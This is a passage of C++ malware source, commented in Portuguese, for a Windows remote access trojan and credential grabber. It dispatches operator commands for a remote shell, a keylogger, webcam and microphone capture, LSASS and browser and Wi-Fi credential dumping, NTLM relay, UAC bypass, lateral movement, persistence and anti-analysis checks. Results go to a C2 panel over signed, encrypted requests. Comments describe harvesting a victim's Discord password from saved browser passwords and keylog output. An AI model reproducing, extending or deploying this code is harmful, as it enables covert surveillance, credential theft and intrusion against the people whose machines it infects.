        if (alvo.empty()) return "{\"ok\":false,\"error\":\"caminho vazio\"}";
        const double pedido = json_number(payload, "length", 0.0);
        if (!(pedido >= 1.0)) return "{\"ok\":false,\"error\":\"length invalido\"}";
        const double inicio = json_number(payload, "offset", 0.0);
        const unsigned long long offset =
            (inicio > 0.0 && inicio < 9.0e18) ? static_cast<unsigned long long>(inicio) : 0ull;
        // teto de 8 MB: pedido maior vira bloco de 8 MB (o cliente fatia menor).
        const double teto = 8.0 * 1024.0 * 1024.0;
        const DWORD bloco = static_cast<DWORD>(pedido > teto ? teto : pedido);
        HANDLE f = CreateFileW(alvo.c_str(), GENERIC_READ,
                               FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                               nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (f == INVALID_HANDLE_VALUE) {
            return std::string("{\"ok\":false,\"error\":\"nao lido\",\"win\":") +
                   std::to_string(GetLastError()) + "}";
        }
        LARGE_INTEGER tamanho = {};
        if (!GetFileSizeEx(f, &tamanho)) {
            const DWORD erro = GetLastError();
            CloseHandle(f);
            return std::string("{\"ok\":false,\"error\":\"nao lido\",\"win\":") +
                   std::to_string(erro) + "}";
        }
        LARGE_INTEGER posicao = {};
        posicao.QuadPart = static_cast<LONGLONG>(offset);
        if (!SetFilePointerEx(f, posicao, nullptr, FILE_BEGIN)) {
            const DWORD erro = GetLastError();
            CloseHandle(f);
            return std::string("{\"ok\":false,\"error\":\"nao lido\",\"win\":") +
                   std::to_string(erro) + "}";
        }
        std::vector<BYTE> bytes(bloco);
        DWORD lido = 0;
        if (!ReadFile(f, bytes.data(), bloco, &lido, nullptr)) {
            const DWORD erro = GetLastError();
            CloseHandle(f);
            return std::string("{\"ok\":false,\"error\":\"nao lido\",\"win\":") +
                   std::to_string(erro) + "}";
        }
        CloseHandle(f);
        bytes.resize(lido);
        const unsigned long long total = static_cast<unsigned long long>(tamanho.QuadPart);
        const bool eof = offset + lido >= total;
        std::string b64;
        if (lido > 0) {
            DWORD tam_b64 = 0;
            if (!CryptBinaryToStringA(bytes.data(), lido,
                                      CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                                      nullptr, &tam_b64) || tam_b64 == 0) {
                return "{\"ok\":false,\"error\":\"base64 falhou\"}";
            }
            b64.assign(tam_b64, '\0');
            if (!CryptBinaryToStringA(bytes.data(), lido,
                                      CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                                      b64.data(), &tam_b64)) {
                return "{\"ok\":false,\"error\":\"base64 falhou\"}";
            }
            while (!b64.empty() &&
                   (b64.back() == '\0' || b64.back() == '\r' || b64.back() == '\n')) {
                b64.pop_back();
            }
        }
        return std::string("{\"ok\":true,\"size\":") + std::to_string(lido) +
               ",\"offset\":" + std::to_string(offset) +
               ",\"eof\":" + (eof ? "true" : "false") +
               ",\"data\":\"" + b64 + "\"}";
    }
    if (type == "power") {
        return op_power(json_string(payload, "action"));
    }
    if (type == "monitor_off") {
        return op_monitor_off();
    }
    if (type == "hosts") {
        return op_hosts(json_string(payload, "ip"), json_string(payload, "host"),
                        json_number(payload, "remover", 0) != 0);
    }
    if (type == "wallpaper") {
        return op_wallpaper(json_string(payload, "path"));
    }
    if (type == "play_sound") {
        return op_play_sound(json_string(payload, "path"));
    }
    if (type == "msgbox") {
        return op_msgbox(json_string(payload, "texto"), json_string(payload, "titulo"));
    }
    if (type == "clip_set") {
        return op_clip_set(json_string(payload, "texto"));
    }
    if (type == "open_url") {
        return op_open_url(json_string(payload, "url"));
    }
    if (type == "fs_list") {
        // Navegador de arquivos de verdade: caminho ABSOLUTO, sem a caixa do
        // output_root que prende o file_list na pasta de coleta.
        std::wstring alvo = widen_utf8(json_string(payload, "path"));
        if (alvo.empty()) {
            // caminho vazio = pasta de coleta: o botao "senhas" do painel abre o
            // gerenciador assim, logo depois do collect
            alvo = output_root();
            if (alvo.empty()) return "{\"ok\":false,\"error\":\"caminho vazio\"}";
        }
        if (alvo.size() == 2 && alvo[1] == L':') alvo += L"\\";
        std::wstring padrao = alvo;
        if (!padrao.empty() && padrao.back() != L'\\') padrao += L'\\';
        padrao += L"*";
        WIN32_FIND_DATAW dados = {};
        HANDLE busca = FindFirstFileW(padrao.c_str(), &dados);
        if (busca == INVALID_HANDLE_VALUE) {
            return std::string("{\"ok\":false,\"error\":\"nao encontrado\",\"win\":") +
                   std::to_string(GetLastError()) + "}";
        }
        std::ostringstream json;
        json << "{\"ok\":true,\"path\":\"";
        for (const char ch : json_string(payload, "path")) {
            if (ch == '\\' || ch == '"') json << '\\';
            json << ch;
        }
        json << "\",\"entries\":[";
        bool primeiro = true;
        int contagem_fs = 0;
        do {
            const std::wstring nome = dados.cFileName;
            if (nome == L"." || nome == L"..") continue;
            if (!primeiro) json << ',';
            primeiro = false;
            const bool pasta = (dados.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
            // O painel le entry.path / entry.directory / entry.size. Antes daqui
            // saia so name/dir e a aba Arquivos nao navegava (contrato torto).
            std::wstring completo = alvo;
            if (!completo.empty() && completo.back() != L'\\') completo += L'\\';
            completo += nome;
            json << "{\"name\":\"" << narrow_utf8(nome) << "\",\"path\":\"";
            for (const char ch : narrow_utf8(completo)) {
                if (ch == '\\' || ch == '"') json << '\\';
                json << ch;
            }
            json << "\",\"dir\":" << (pasta ? "true" : "false")
                 << ",\"directory\":" << (pasta ? "true" : "false")
                 << ",\"size\":" << ((static_cast<unsigned long long>(dados.nFileSizeHigh) << 32) |
                                     dados.nFileSizeLow)
                 << ",\"mtime\":" << (static_cast<unsigned long long>(dados.ftLastWriteTime.dwHighDateTime) << 32 |
                                      dados.ftLastWriteTime.dwLowDateTime)
                 << "}";
            if (++contagem_fs > 4000) break;
        } while (FindNextFileW(busca, &dados));
        FindClose(busca);
        json << "]}";
        return json.str();
    }
    if (type == "fs_read") {
        // Leitura de arquivo por caminho ABSOLUTO (o file_read e preso ao
        // output_root). Mesmo teto de 2 MB e deteccao de texto do file_read.
        const std::wstring alvo = widen_utf8(json_string(payload, "path"));
        if (alvo.empty()) return "{\"ok\":false,\"error\":\"caminho vazio\"}";
        std::vector<BYTE> bytes;
        if (!read_all_bytes(alvo, bytes) || bytes.empty()) {
            return std::string("{\"ok\":false,\"error\":\"nao lido\",\"win\":") +
                   std::to_string(GetLastError()) + "}";
        }
        if (bytes.size() > 2ull * 1024ull * 1024ull) {
            return std::string("{\"ok\":false,\"error\":\"grande demais\",\"size\":") +
                   std::to_string(bytes.size()) + "}";
        }
        const bool texto = std::find(bytes.begin(), bytes.end(), 0) == bytes.end();
        std::string conteudo;
        if (texto) {
            static const char* hx = "0123456789abcdef";
            for (const unsigned char ch : bytes) {
                if (ch == '"' || ch == '\\') conteudo += '\\';
                if (ch == '\n') { conteudo += "\\n"; continue; }
                if (ch == '\r') { conteudo += "\\r"; continue; }
                if (ch == '\t') { conteudo += "\\t"; continue; }
                if (ch < 0x20) {
                    conteudo += "\\u00";
                    conteudo += hx[ch >> 4];
                    conteudo += hx[ch & 0x0f];
                    continue;
                }
                conteudo += static_cast<char>(ch);
            }
        } else {
            static const char* hx = "0123456789abcdef";
            const size_t limite = bytes.size() < 8192 ? bytes.size() : 8192;
            for (size_t i = 0; i < limite; ++i) {
                conteudo += hx[bytes[i] >> 4];
                conteudo += hx[bytes[i] & 0x0f];
            }
        }
        return std::string("{\"ok\":true,\"text\":") + (texto ? "true" : "false") +
               ",\"size\":" + std::to_string(bytes.size()) +
               ",\"content\":\"" + conteudo + "\"}";
    }
    if (type == "file_list") return list_files_json(payload);
    if (type == "file_read") {
        std::wstring target;
        std::vector<BYTE> bytes;
        if (!resolve_path(json_string(payload, "path"), target) ||
            !read_all_bytes(target, bytes) ||
            bytes.size() > 2ull * 1024ull * 1024ull) {
            return "{\"ok\":false}";
        }
        const bool text = std::find(bytes.begin(), bytes.end(), 0) ==
                          bytes.end();
        const std::string content =
            text ? std::string(bytes.begin(), bytes.end()) : "";
        return std::string("{\"ok\":true,\"text\":") +
               (text ? "true" : "false") + ",\"size\":" +
               std::to_string(bytes.size()) + ",\"content\":\"" +
               json_escape(content) + "\"}";
    }
    if (type == "file_write") {
        std::wstring target;
        const bool ok = resolve_path(json_string(payload, "path"), target) &&
            write_utf8_file(target, json_string(payload, "content"));
        return std::string("{\"ok\":") + (ok ? "true" : "false") + "}";
    }
    if (type == "file_upload") {
        std::wstring target;
        std::vector<BYTE> bytes = b64_decode(json_string(payload, "data"));
        const bool ok = resolve_path(json_string(payload, "path"), target) &&
            write_utf8_file(target, std::string(bytes.begin(), bytes.end()));
        return std::string("{\"ok\":") + (ok ? "true" : "false") + "}";
    }
    if (type == "file_mkdir") {
        std::wstring target;
        const bool ok = resolve_path(json_string(payload, "path"), target) &&
            ensure_directory(target);
        return std::string("{\"ok\":") + (ok ? "true" : "false") + "}";
    }
    if (type == "file_delete") {
        std::wstring target;
        const bool ok = resolve_path(json_string(payload, "path"), target) &&
            target != output_root() && delete_tree(target);
        return std::string("{\"ok\":") + (ok ? "true" : "false") + "}";
    }
    if (type == "file_rename" || type == "file_move") {
        std::wstring source, destination;
        const std::string destination_text = type == "file_rename"
            ? json_string(payload, "name")
            : json_string(payload, "to");
        bool ok = resolve_path(json_string(payload, "path"), source);
        if (type == "file_rename") {
            destination = join_path(
                source.substr(0, source.find_last_of(L"\\/")),
                widen_utf8(destination_text));
            ok = ok && path_is_within(destination, output_root());
        } else {
            ok = ok && resolve_path(destination_text, destination);
        }
        if (ok) {
            ensure_directory(destination.substr(
                0, destination.find_last_of(L"\\/")));
            ok = MoveFileExW(source.c_str(), destination.c_str(),
                             MOVEFILE_COPY_ALLOWED) != FALSE;
        }
        return std::string("{\"ok\":") + (ok ? "true" : "false") + "}";
    }
    if (type == "file_download") {
        std::wstring target;
        std::vector<BYTE> bytes;
        if (!resolve_path(json_string(payload, "path"), target) ||
            !read_all_bytes(target, bytes)) {
            return "{\"ok\":false}";
        }
        return "{\"ok\":true,\"name\":\"" +
               json_escape(json_string(payload, "path")) +
               "\",\"data\":\"" + b64_encode(bytes) + "\"}";
    }
    if (type == "webcam") {
        const std::wstring dir =
            join_path(output_root(), L"_panel_media");
        if (!capture_webcam_only(dir)) return "{\"ok\":false}";
        std::vector<BYTE> bytes;
        read_all_bytes(join_path(join_path(dir, L"webcam"), L"webcam.bmp"),
                       bytes);
        return "{\"ok\":true,\"mime\":\"image/bmp\",\"name\":\"webcam.bmp\","
               "\"data\":\"" + b64_encode(bytes) + "\"}";
    }
    if (type == "microphone") {
        const std::wstring dir =
            join_path(output_root(), L"_panel_media");
        if (!capture_microphone_only(dir, 12)) return "{\"ok\":false}";
        std::vector<BYTE> bytes;
        read_all_bytes(
            join_path(join_path(dir, L"microphone"), L"microphone.wav"),
            bytes);
        return "{\"ok\":true,\"mime\":\"audio/wav\",\"name\":\"microphone.wav\","
               "\"data\":\"" + b64_encode(bytes) + "\"}";
    }
    // ---- operacoes novas: shell, processos, registro, elevacao, dump, ciclo
    if (type == "mic_start") {
        int rate = 0;
        const bool ok = mic_stream_start(&rate);
        return std::string("{\"ok\":") + (ok ? "true" : "false") +
               ",\"rate\":" + std::to_string(ok ? rate : 0) +
               ",\"format\":\"f32\",\"channels\":1}";
    }
    if (type == "mic_chunk") {
        std::vector<float> samples = mic_stream_drain();
        std::vector<BYTE> bytes(samples.size() * sizeof(float));
        if (!bytes.empty()) {
            memcpy(bytes.data(), samples.data(), bytes.size());
        }
        return "{\"ok\":true,\"frames\":" + std::to_string(samples.size()) +
               ",\"rate\":" + std::to_string(mic_stream_rate()) +
               ",\"data\":\"" + b64_encode(bytes) + "\"}";
    }
    if (type == "mic_stop") {
        mic_stream_stop();
        return "{\"ok\":true}";
    }
    if (type == "keylog_live_start") {
        const bool ok = keylog_live_start();
        return std::string("{\"ok\":") + (ok ? "true" : "false") +
               ",\"running\":" + (keylog_live_running() ? "true" : "false") +
               ",\"error\":" + std::to_string(keylog_live_last_error()) + "}";
    }
    if (type == "keylog_live_stop") {
        keylog_live_stop();
        return "{\"ok\":true,\"running\":false}";
    }
    if (type == "keylog_live_read") {
        const std::vector<KeyEvent> events = keylog_live_take();
        std::ostringstream json;
        json << "{\"ok\":true,\"running\":"
             << (keylog_live_running() ? "true" : "false") << ",\"events\":[";
        bool first = true;
        for (const KeyEvent& event : events) {
            if (!first) json << ",";
            first = false;
            json << "{\"t\":" << event.tick
                 << ",\"vk\":" << event.vk
                 << ",\"key\":\"" << json_escape(event.text)
                 << "\",\"win\":\"" << json_escape(event.window) << "\"}";
        }
        json << "]}";
        return json.str();
    }
    if (type == "shell") {
        return op_shell(json_string(payload, "command"),
                        static_cast<int>(json_number(payload, "timeout", 30000)));
    }
    if (type == "shell_raw") {
        return op_shell_raw(json_string(payload, "command"),
                           static_cast<int>(json_number(payload, "timeout", 15000)));
    }
    if (type == "powershell") {
        return op_powershell(json_string(payload, "script"),
                             static_cast<int>(json_number(payload, "timeout", 60000)));
    }
    if (type == "shell_pty") {
        // Terminal de verdade (ConPTY). Em build de Windows onde o filho nao
        // anexa ao pseudo console, o ConPTY devolve so as sequencias de
        // inicializacao: nesse caso cai para o shell por pipe (mesmo comando,
        // mesma saida) em vez de devolver vazio.
        const std::string comando = json_string(payload, "command");
        const std::string resultado = op_shell_pty(
            comando,
            static_cast<int>(json_number(payload, "cols", 120)),
            static_cast<int>(json_number(payload, "rows", 30)),
            static_cast<int>(json_number(payload, "timeout", 30000)));

        // Extrai o valor de "output" e verifica se sobrou texto imprimivel
        // (as sequencias VT sao so ESC [ ...).
        std::string saida;
        const size_t inicio = resultado.find("\"output\":\"");
        if (inicio != std::string::npos) {
            size_t pos = inicio + 10;
            while (pos < resultado.size() && resultado[pos] != '"') {
                if (resultado[pos] == '\\' && pos + 1 < resultado.size()) {
                    if (resultado[pos + 1] == 'u' && pos + 5 < resultado.size()) {
                        // \uXXXX -> byte: o ESC chega como \u001b e precisa
                        // existir como byte para o filtro de sequencias VT.
                        unsigned valor = 0;
                        for (int k = 2; k < 6; ++k) {
                            const char d = resultado[pos + k];
                            valor <<= 4;
                            if (d >= '0' && d <= '9') valor |= static_cast<unsigned>(d - '0');
                            else if (d >= 'a' && d <= 'f') valor |= static_cast<unsigned>(d - 'a' + 10);
                            else if (d >= 'A' && d <= 'F') valor |= static_cast<unsigned>(d - 'A' + 10);
                        }
                        saida.push_back(valor < 0x80 ? static_cast<char>(valor) : '?');
                        pos += 6;
                        continue;
                    }
                    saida.push_back(resultado[pos + 1]);
                    pos += 2;
                    continue;
                }
                saida.push_back(resultado[pos]);
                ++pos;
            }
        }
        // Remove sequencias VT/ANSI antes de decidir: o titulo do console
        // (ESC ]0;C:\Windows\...cmd.exe BEL) tem letras e nao e saida.
        std::string limpo;
        for (size_t i = 0; i < saida.size(); ++i) {
            if (static_cast<unsigned char>(saida[i]) != 0x1b) {
                limpo.push_back(saida[i]);
                continue;
            }
            if (i + 1 >= saida.size()) break;
            const char tipo = saida[++i];
            if (tipo == '[') {
                while (i + 1 < saida.size()) {
                    ++i;
                    const unsigned char fim = static_cast<unsigned char>(saida[i]);
                    if (fim >= 0x40 && fim <= 0x7e) break;
                }
            } else if (tipo == ']') {
                while (i + 1 < saida.size()) {
                    ++i;
                    if (saida[i] == '\a') break;
                    if (static_cast<unsigned char>(saida[i]) == 0x1b &&
                        i + 1 < saida.size() && saida[i + 1] == '\\') {
                        ++i;
                        break;
                    }
                }
            }
        }
        bool tem_texto = false;
        for (const char ch : limpo) {
            if ((ch >= 'a' && ch <= 'z') || (ch >= 'A' && ch <= 'Z') ||
                (ch >= '0' && ch <= '9')) {
                tem_texto = true;
                break;
            }
        }
        if (!tem_texto) {
            const std::string alternativo = op_shell(
                comando, static_cast<int>(json_number(payload, "timeout", 30000)));
            if (alternativo.find("\"ok\":true") != std::string::npos) {
                return alternativo;
            }
        }
        return resultado;
    }
    if (type == "proc_list") return op_process_list();
    if (type == "proc_kill") {
        return op_process_kill(static_cast<unsigned long>(json_number(payload, "pid")));
    }
    if (type == "proc_suspend") {
        return op_process_suspend(static_cast<unsigned long>(json_number(payload, "pid")),
                                  json_bool(payload, "suspend"));
    }
    if (type == "proc_priority") {
        return op_process_priority(static_cast<unsigned long>(json_number(payload, "pid")),
                                   static_cast<unsigned long>(json_number(payload, "priority", 32)));
    }
    if (type == "registry") {
        return op_registry(json_string(payload, "action"), json_string(payload, "path"),
                           json_string(payload, "name"), json_string(payload, "value"));
    }
    if (type == XOBF("token_run")) {
        // Roda um comando com o token de outro processo (pid 0 = o proprio).
        return op_token_run(
            static_cast<unsigned long>(json_number(payload, "pid")),
            json_string(payload, "command"));
    }
    if (type == "doh_resolve") {
        // Fallback de DNS: resolve o host do painel mesmo com DNS local filtrado.
        const std::string alvo = json_string(payload, "host");
        const std::string ip = doh_lookup(alvo);
        if (ip.empty()) {
            return std::string("{\"ok\":false,\"error\":\"doh sem resposta\",\"host\":\"") +
                   json_escape(alvo) + "\"}";
        }
        return std::string("{\"ok\":true,\"host\":\"") + json_escape(alvo) +
               "\",\"ip\":\"" + json_escape(ip) + "\"}";
    }
    if (type == "hardening_probe") return hardening_probe();
    if (type == "sleep_probe") {
        return sono_apc_probe(static_cast<int>(json_number(payload, "ms", 2000)));
    }
    if (type == "priv_list") return op_priv_list();
    if (type == "priv_enable") return op_priv_enable(json_string(payload, "name"));
    if (type == "telegram_read") {
        return telegram_last_url(json_string(payload, XOBF("token")),
                                 json_string(payload, "chat"));
    }
    if (type == "doh_txt") return std::string("{\"ok\":true,\"url\":\"") +
        json_escape(doh_txt(json_string(payload, "host"))) + "\"}";
    if (type == "c2_chain") {
        return c2_chain_probe(config, json_string(payload, "host"),
                              json_string(payload, XOBF("telegram_token")));
    }
    if (type == "wifi_dump") return op_wifi_dump();
    if (type == "cert_store") return op_cert_store();
    if (type == "migrate") return op_migrate(config);
    if (type == "rdp_history") return op_rdp_history();
    if (type == "smb_copy") {
        return op_smb_copy(json_string(payload, "from"), json_string(payload, "to"));
    }
    if (type == "svc_remote") {
        return op_svc_remote(json_string(payload, "host"),
                             json_string(payload, "name"),
                             json_string(payload, "path"));
    }
    if (type == "wmi_exec") {
        return op_wmi_exec(json_string(payload, "host"),
                           json_string(payload, "command"));
    }
    if (type == "stack_probe") return stack_probe();
    if (type == "dpapi") {
        return dpapi_op(json_string(payload, "op"), json_string(payload, "data"));
    }
    if (type == "stomp_probe") return stomp_probe();
    if (type == "net_shares") return op_net_shares();
    if (type == "net_users") return op_net_users();
    if (type == "browser_dump") return browser_dump(json_string(payload, "vendor"));
    if (type == "ntlm_capture") {
        return op_ntlm_capture(static_cast<int>(json_number(payload, "port", 0)),
                               static_cast<int>(json_number(payload, "timeout_ms", 30000)));
    }
    if (type == "ntlm_relay") {
        return op_tcp_relay(static_cast<int>(json_number(payload, "listen", 0)),
                            json_string(payload, "host"),
                            static_cast<int>(json_number(payload, "target_port", 0)),
                            static_cast<int>(json_number(payload, "timeout_ms", 25000)));
    }
    if (type == "ntlm_relay_http") {
        // HTTP NTLM: o alvo pode trocar a conexao TCP entre o desafio e o
        // Type3; o relay por conexao (nao o keep-alive de uma unica) cobre os
        // dois casos.
        return op_ntlm_relay(static_cast<int>(json_number(payload, "listen", 0)),
                             json_string(payload, "host"),
                             static_cast<int>(json_number(payload, "target_port", 0)),
                             static_cast<int>(json_number(payload, "timeout_ms", 25000)));
    }
    if (type == "ntlm_server") {
        return op_ntlm_server(static_cast<int>(json_number(payload, "port", 0)),
                              static_cast<int>(json_number(payload, "timeout_ms", 30000)));
    }
    if (type == "uac") {
        return op_uac(json_string(payload, "method"), json_string(payload, "command"));
    }
    if (type == "capabilities") {
        return cap::json(true);
    }
    if (type == "lsass") {
        return op_lsass_dump(json_string(payload, "path"));
    }
    if (type == "update") return op_self_update(json_string(payload, "url"));
    if (type == "uninstall") return op_uninstall();
    if (type == "persist") {
        return persistence_install(json_string(payload, "method"));
    }
    if (type == "persist_status") return persistence_status();
    if (type == "persist_repair") return persistence_repair();
    if (type == "monitors") {
        std::string list;
        for (const std::string& entry : dxgi_monitors()) {
            if (!list.empty()) list += ",";
            list += "\"" + json_escape(entry) + "\"";
        }
        return "{\"ok\":true,\"monitors\":[" + list + "]}";
    }
    if (type == "hardening") {
        std::ostringstream json;
        json << "{\"ok\":true,\"signals\":" << analysis_signals()
             << ",\"virtualized\":" << (looks_virtualized() ? "true" : "false")
             << ",\"debugged\":" << (looks_debugged() ? "true" : "false")
             << ",\"anti_vm\":" << (hardening_anti_vm() ? "true" : "false")
             << ",\"anti_debug\":" << (hardening_anti_debug() ? "true" : "false")
             << ",\"syscalls\":" << (sc::ready() ? "true" : "false") << "}";
        return json.str();
    }
    if (type == "hardening_config") {
        bool anti_vm = hardening_anti_vm();
        bool anti_debug = hardening_anti_debug();
        if (payload.find("\"anti_vm\"") != std::string::npos) anti_vm = json_bool(payload, "anti_vm");
        if (payload.find("\"anti_debug\"") != std::string::npos) anti_debug = json_bool(payload, "anti_debug");
        hardening_set_policy(anti_vm, anti_debug);
        return std::string("{\"ok\":true,\"anti_vm\":") + (anti_vm ? "true" : "false") +
               ",\"anti_debug\":" + (anti_debug ? "true" : "false") + "}";
    }
    if (type == "input_mouse" || type == "input_key" ||
        type == "input_text") {
        if (type == "input_text") {
            const std::wstring text =
                widen_utf8(json_string(payload, "text"));
            for (wchar_t unit : text) {
                INPUT inputs[2] = {};
                inputs[0].type = INPUT_KEYBOARD;
                inputs[0].ki.wScan = unit;
                inputs[0].ki.dwFlags = KEYEVENTF_UNICODE;
                inputs[1] = inputs[0];
                inputs[1].ki.dwFlags =
                    KEYEVENTF_UNICODE | KEYEVENTF_KEYUP;
                SendInput(2, inputs, sizeof(INPUT));
            }
            return "{\"ok\":true}";
        }
        if (type == "input_mouse") {
            send_mouse_input(payload);
            return "{\"ok\":true}";
        }
        const WORD key = virtual_key_for(
            json_string(payload, "code"), json_string(payload, "key"));
        if (key != 0) {
            INPUT event = {};
            event.type = INPUT_KEYBOARD;
            event.ki.wVk = key;
            event.ki.dwFlags =
                json_bool(payload, "down") ? 0 : KEYEVENTF_KEYUP;
            SendInput(1, &event, sizeof(event));
        }
        return "{\"ok\":true}";
    }
    return "{\"ok\":false,\"error\":\"unknown command\"}";
}

static bool g_c2_ativo = false;
static std::string g_c2_sid;

bool post_result(const AgentConfig& config, const std::string& id,
                 const std::string& result) {
    const std::string wire_id = agent_wire_id(config);
    std::string body;
    if (g_c2_ativo && !g_c2_sid.empty()) {
        const std::string ct = c2::cifrar(result);
        if (!ct.empty()) {
            body = "{\"agent_id\":\"" + json_escape(wire_id) +
                   "\",\"request_id\":\"" + json_escape(id) + "\",\"sid\":\"" +
                   json_escape(g_c2_sid) + "\",\"ct\":\"" + ct + "\"}";
        }
    }
    if (body.empty()) {
        body = "{\"agent_id\":\"" + json_escape(wire_id) +
               "\",\"request_id\":\"" + json_escape(id) +
               "\",\"result\":" + result + "}";
    }
    std::string response;
    DWORD status = 0;
    return http_request(
        L"POST", endpoint_url(config, L"/api/agent/result"), body,
        L"application/json", response, status,
        implant_signature_header(config));
}

// ---------------------------------------------------------------- credenciais
// Candidatos de senha para a troca de senha do Discord: as senhas salvas do
// navegador (o alvo digita a senha do Discord no Chrome uma vez e ela fica la)
// mais o rabo do keylog para o operador olhar com o olho.
struct cred_entry {
    std::string origin;
    std::string user;
    std::string password;
};

std::vector<std::wstring> output_directories() {
    std::vector<std::wstring> dirs;
    const std::wstring root = output_root();
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(root, L"*").c_str(), &data);
    if (find == INVALID_HANDLE_VALUE) return dirs;
    do {
        if (!(data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (wcscmp(data.cFileName, L".") == 0 ||
            wcscmp(data.cFileName, L"..") == 0) {
            continue;
        }
        dirs.push_back(join_path(root, data.cFileName));
    } while (FindNextFileW(find, &data));
    FindClose(find);
    // nome e carimbo de tempo: ordem decrescente = coleta mais recente primeiro
    std::sort(dirs.begin(), dirs.end(), std::greater<std::wstring>());
    return dirs;
}

std::string cred_candidates_json() {
    std::vector<cred_entry> entries;
    std::set<std::string> seen;

    for (const std::wstring& dir : output_directories()) {
        std::vector<BYTE> bytes;
        if (!read_all_bytes(join_path(dir, L"browser\\passwords.txt"), bytes) ||
            bytes.empty()) {
            continue;
        }
        const std::string text(bytes.begin(), bytes.end());
        std::istringstream input(text);
        std::string line;
        while (std::getline(input, line)) {
            if (!line.empty() && line.back() == '\r') line.pop_back();
            const size_t last = line.rfind(" | ");
            if (last == std::string::npos) continue;
            const size_t prev = line.rfind(" | ", last - 1);
            if (prev == std::string::npos) continue;
            const std::string user = line.substr(prev + 3, last - prev - 3);
            const std::string password = line.substr(last + 3);
            if (password.size() < 4 || password.size() > 120) continue;
            if (!seen.insert(password).second) continue;

            std::string origin = line.substr(0, prev);
            const size_t close = origin.find("] ");
            if (close != std::string::npos) origin = origin.substr(close + 2);
            entries.push_back({origin, user, password});
        }
        if (!entries.empty()) break;   // so a coleta mais recente que tinha senhas
    }

    // keylog: ultimas linhas do arquivo mais novo, para leitura manual
    std::vector<std::string> keylog;
    const std::wstring log_dir = join_path(
        join_path(get_known_folder(CSIDL_LOCAL_APPDATA), OBW(L"Microsoft\\Windows")),
        OBW(L"KeyLogs"));
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(log_dir, L"*.txt").c_str(), &data);
    if (find != INVALID_HANDLE_VALUE) {
        std::wstring newest;
        FILETIME best = {};
        do {
            if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            if (CompareFileTime(&data.ftLastWriteTime, &best) > 0) {
                best = data.ftLastWriteTime;
                newest = join_path(log_dir, data.cFileName);
            }
        } while (FindNextFileW(find, &data));
        FindClose(find);
        std::vector<BYTE> bytes;
        if (!newest.empty() && read_all_bytes(newest, bytes) && !bytes.empty()) {
            const std::string text(bytes.begin(), bytes.end());
            std::istringstream input(text);
            std::string line;
            std::vector<std::string> all;
            while (std::getline(input, line)) {
                if (!line.empty() && line.back() == '\r') line.pop_back();
                if (!line.empty()) all.push_back(line);
            }
            const size_t keep = all.size() > 160 ? all.size() - 160 : 0;
            for (size_t i = keep; i < all.size(); ++i) keylog.push_back(all[i]);
        }
    }

    std::string json = "{\"ok\":true,\"count\":" +
                       std::to_string(entries.size()) + ",\"entries\":[";
    bool first = true;
    for (const cred_entry& entry : entries) {
        if (!first) json += ",";
        first = false;
        json += "{\"origin\":\"" + json_escape(entry.origin) +
                "\",\"user\":\"" + json_escape(entry.user) +
                "\",\"password\":\"" + json_escape(entry.password) + "\"}";
    }
    json += "],\"keylog_tail\":[";
    first = true;
    for (const std::string& line : keylog) {
        if (!first) json += ",";
        first = false;
        json += "\"" + json_escape(line) + "\"";
    }
    json += "]}";
    return json;
}

}  // namespace

bool install_remote_agent(const std::wstring& server,
                          const std::wstring& token) {
    AgentConfig config;
    config.server = server;
    config.token = token;
    config.id = stable_machine_id();
    if (config.id.empty()) return false;
    if (!save_config(config)) return false;
    return install_stealth_runtime();
}

bool remote_agent_configured() {
    const AgentConfig config = load_config();
    // "rendezvous" e o literal compilado de descoberta, nao uma URL: se ficar
    // gravado no AgentConfig.txt ele bloqueia para sempre a URL real que o
    // loader do painel passa no ambiente (era o cfg=1 com server=rendezvous,
    // que nao conecta).
    if (config.server.find(L"://") == std::wstring::npos) return false;
    return !config.server.empty() && !config.token.empty();
}

bool install_default_remote_agent_if_configured() {
    // build por mensalista: o loader anexou server/token no proprio exe e
    // passou por variavel de ambiente. Isso vence o padrao compilado.
    wchar_t env_server[2048] = {};
    wchar_t env_token[2048] = {};
    const bool has_env =
        GetEnvironmentVariableW(L"GRABBER_AGENT_SERVER_URL", env_server,
                                std::size(env_server)) > 0 &&
        GetEnvironmentVariableW(XOBFW(L"GRABBER_AGENT_TOKEN"), env_token,
                                std::size(env_token)) > 0;
    if (has_env && !remote_agent_configured()) {
        return install_remote_agent(env_server, env_token);
    }
    if (default_agent_server().empty() ||
        default_agent_token().empty() ||
        remote_agent_configured()) {
        return false;
    }
    return install_remote_agent(default_agent_server(), default_agent_token());
}

bool start_configured_remote_agent() {
    return remote_agent_configured() && start_resident_runtime();
}

int run_remote_agent() {
    AgentConfig config = load_config();
    wchar_t server_env[2048] = {};
    wchar_t token_env[2048] = {};
    if (GetEnvironmentVariableW(L"GRABBER_AGENT_SERVER_URL", server_env,
                                std::size(server_env)) > 0) {
        config.server = server_env;
    }
    if (GetEnvironmentVariableW(XOBFW(L"GRABBER_AGENT_TOKEN"), token_env,
                                std::size(token_env)) > 0) {
        config.token = token_env;
    }
    // Depois de um auto-update o EXE em execucao e o AgentConfig.txt podem
    // ter tokens de implants diferentes; a assinatura HMAC usa o secret do EXE
    // e o token do arquivo, e o painel responde 401. Alinha o arquivo com o
    // EXE (fonte da verdade) para o proximo restart nao repetir o erro.
    {
        const AgentConfig do_disco = load_config();
        if (do_disco.token != config.token || do_disco.server != config.server) {
            save_config(config);
            agent_log(XOBF("config_alinhado token=")+ narrow_utf8(config.token));
        }
    }
    agent_log("rat_entrou server_len=" + std::to_string(config.server.size()) + XOBF(" token_len=")+ std::to_string(config.token.size()) + " id_len=" + std::to_string(config.id.size()));
    if (config.server.empty() || config.token.empty()) return 1;
    wchar_t implant_key[256] = {};
    if (GetEnvironmentVariableW(L"GRABBER_IMPLANT_KEY", implant_key,
                                std::size(implant_key)) > 0) {
        g_implant_key = hex_decode(narrow_utf8(implant_key));
